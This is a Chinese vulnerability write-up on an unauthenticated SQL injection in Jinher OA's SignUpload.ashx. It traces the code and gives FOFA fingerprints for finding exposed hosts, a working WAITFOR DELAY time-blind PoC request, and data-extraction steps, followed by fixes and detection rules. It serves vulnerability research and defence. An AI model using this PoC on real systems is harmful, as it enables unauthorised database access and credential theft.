---
id: web-generic-sqli-jhsoft-signupload-ashx-token-split-concat-mssql-time-blind
title: 金和OA SignUpload.ashx 未授权 SQL 注入：token 下划线分割第一段直接拼入 getDocInfo 的 AskID 条件，MSSQL WAITFOR DELAY 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: jhsoft-signupload-token-askid-concat-mssql-time-blind
tags:
- web
- sqli
- aspnet
- ashx
- mssql
- time-based
- waitfor
- unauth
- jhsoft
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1172
  verified_at: '2026-12-13T16:51:26+08:00'
  notes: 已对照原文全文与13张图核对：SignUpload IHttpHandler 的 ProcessRequest 取 token/filename、token 按下划线 Split 后 array[0] 作 AskID 传入 getDocInfo、getDocInfo 中 AskID 直接拼入 from vw_AskInfo where AskID=、DBOperatorFactory 返回 SqlDBOperator、ExecSQLReDataTable/ExecSQL/ReturnDataTable/SqlDataAdapter.Fill/FillInternal 的 ExecuteReader 执行链均与 dnSpy 截图一致；图13 PoC GET token=1;WAITFOR DELAY 0:0:1-- and 1=1_123_123 返回 200、1126ms、IIS 10.0/ASP.NET 4.0.30319 与卡一致。dedup_poll 候选为金和 OA 其它端点与 MSSQL WAITFOR 语法卡，均 related 非同链，独立成卡成立。未复现；边界已在卡内注明（需 vw_AskInfo 存在/后端 SQL Server）。
url: /docs/web/generic/sqli/web-generic-sqli-jhsoft-signupload-ashx-token-split-concat-mssql-time-blind/
draft: false
kb_aliases:
- 金和OA SQL注入
- SignUpload.ashx 注入
- Jhsoft.Web.ask SignUpload
- token 下划线分割注入
- getDocInfo AskID 拼接
- WAITFOR DELAY 时间盲注
---

## 一句话结论

金和OA 的 `JHSoft.Web.Ask.SignUpload`（`SignUpload.ashx`，实现 `IHttpHandler`）在 `ProcessRequest` 中把查询串 `token` 按 `_` 分割，取 `array[0]` 作为 `text2` 调用 `getDocInfo(AskID)`；`getDocInfo` 用 `StringBuilder` 把 `AskID` 原样拼进 `... from vw_AskInfo where AskID=" + AskID` 并交给数据库操作对象执行，全程无过滤、无参数化，未登录即可注入；SQL Server 下用 `token=1;WAITFOR DELAY '0:0: 1' -- and 1=1_123_123` 观察响应延迟即可确认时间盲注。

## 原理

- **入口无鉴权**：`SignUpload` 直接实现 `IHttpHandler`，`ProcessRequest` 只检查 `Request.QueryString["token"]` 与 `["filename"]` 非空；不校验登录态/权限，任何能访问 `/C6/Jhsoft.Web.ask/SignUpload.ashx` 的人都能到达注入点。
- **token 分割与参数传递**：`this._token.Split('_')` 后若 `array.Length > 1`，`text2 = array[0]`、`value = array[1]`；`text2` 作为 `AskID` 传入 `Ask.getDocInfo(text2)`。因此注入 payload 放在第一个下划线之前，后半段随便填一个非空值即可满足入口条件。
- **SQL 拼接**：`getDocInfo(string AskID)` 里
  `stringBuilder.Append(" from vw_AskInfo where AskID=" + AskID);`
  `AskID` 直接字符串拼接，没有类型转换或参数化。
- **执行链**：`DBOperatorFactory.GetDBOperator()` 按配置返回 `SqlDBOperator`（SQL Server）等实现 → `ExecSQLReDataTable` → `ExecSQL`（按是否在事务中走 `ExecSQLInTrans`/`ExecSQLNotInTrans`）→ `new SqlCommand(QueryString, conn)` → 委托 `ReturnDataTable` → `SqlDataAdapter.Fill(DataTable)` → `FillInternal` 中 `command.ExecuteReader(behavior)`；整条链没有对 SQL 文本做任何过滤。
- **为什么用时间盲注**：页面不直接回显查询结果；SQL Server 的 `WAITFOR DELAY '0:0: 1'` 可使注入语句执行时暂停 1 秒。用 `;` 结束原查询后接 `WAITFOR DELAY`，再用 `--` 注释掉原 SQL 剩余部分（包括拼接的 `and 1=1` 与后续），响应耗时明显增加即证明注入成立。`token` 里的 `_` 会触发分割，payload 自身避免出现下划线即可。
- **危害**：未授权读取数据库全部内容（视图 `vw_AskInfo` 之后的任意查询均可通过 UNION/时间盲注/报错注入完成），也可进一步枚举管理员凭据等敏感数据。

## 触发条件

- 目标为金和OA（指纹如 `body="JHSoft.Web.AddMenu"`、`app="金和网络-金和OA"`），`/C6/Jhsoft.Web.ask/SignUpload.ashx` 可达且无需登录。
- `token` 与 `filename` 均非空，且 `token` 含下划线使 `array.Length > 1`。
- 后端为 SQL Server（原文环境 IIS 10.0 + ASP.NET 4.0.30319，`SqlDBOperator`）；其它数据库驱动同样存在拼接，只是时间盲注语法不同。
- 数据库中存在 `vw_AskInfo` 视图（原 SQL 依赖它，注入语句在原查询出错前先执行）——原文 PoC 通过分号拼接，不依赖原查询结果。

## 利用步骤

1. 用 FOFA 指纹定位资产：`body="JHSoft.Web.AddMenu" || app="金和网络-金和OA" || app="Jinher-OA"`。
2. 直接请求 `GET /C6/Jhsoft.Web.ask/SignUpload.ashx?token=1;WAITFOR DELAY '0:0: 1' -- and 1=1_123_123&filename=1`，对比正常请求耗时；原文响应 200、耗时约 1126ms，证明 `WAITFOR` 生效。
3. 把固定延迟改为条件延迟：`token=1;IF(<条件>) WAITFOR DELAY '0:0:2'--_1`，按响应时间逐位/逐字符推断数据。
4. 也可用 `UNION SELECT`（需与原查询列数对齐）或 `CONVERT(int, ...)` 报错注入快速取数。
5. 注意 payload 中不要出现 `_`（会被拆分），需要下划线的对象名使用 `CHAR(95)` 拼接或改用 `[db].[table]` 等不出现下划线的表达。

## PoC

```http
GET /C6/Jhsoft.Web.ask/SignUpload.ashx?token=1%3BWAITFOR+DELAY+%270%3A0%3A%201%27+--%20and%201=1_123_123&filename=1 HTTP/1.1
Host: target
User-Agent: Mozilla/5.0
```

```text
HTTP/1.1 200 OK
Content-Type: text/html; charset=gb2312
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
# 响应耗时约 1126ms（正常请求为毫秒级），证明 WAITFOR DELAY 被执行
```

原文在 ASP.NET/IIS 环境实测延迟成功；本文未复跑。

## 变体与关联

- **分割位变体**：注入点在 `array[0]`（`AskID`）；`array[1]`（`value`）只做非空判断，不参与 SQL，但可作为“填充值”保证分割条件成立。
- **注入类型变体**：时间盲注之外可用 UNION（按 `select` 列表列数对齐）、报错注入（`CONVERT(int, @@version)` 等），或布尔盲注。
- **同产品关联**：[[web-generic-sqli-jhsoft-addressimportpub-xml-node-concat]]、[[web-generic-sqli-jhsoft-clobfield-readclob-concat]]——金和OA 其它接口的拼接注入；[[web-generic-sqli-dotnet-handler-mssql-param-concat-version]]——.NET handler 中 MSSQL 拼接注入的通用场景。
- **其它面**：`SignUpload` 在 `docInfo.Rows[0]` 校验 `UserName`/`FileName` 后还会走 `UploadAttachment` 上传逻辑，属于同入口的后续攻击面，本文未展开。
- **边界**：需要 `vw_AskInfo` 视图存在且当前数据库账号可查询；若数据库类型不是 SQL Server，`WAITFOR` 不可用，需换对应延时/布尔语法。

## 检测与防御

- **代码**：`getDocInfo`/`AskID` 改为参数化查询或强制 `int` 类型；`SignUpload.ashx` 增加登录态/权限校验，禁止匿名访问。
- **纵深**：数据库最小权限；关闭详细错误回显；应用与数据库间限制超时与并发。
- **检测**：WAF/日志关注 `SignUpload.ashx` 的 `token` 参数中出现 `;`、`WAITFOR`、`IF(`、`CONVERT(`、`--` 等特征；监控同一来源响应时间异常（1s 级规律延迟）；IIS 日志中 `token` 含编码分号的请求。
- **扫描**：资产测绘时对上述指纹主动检查该 handler 是否可达并做无害延时验证（仅授权环境）。
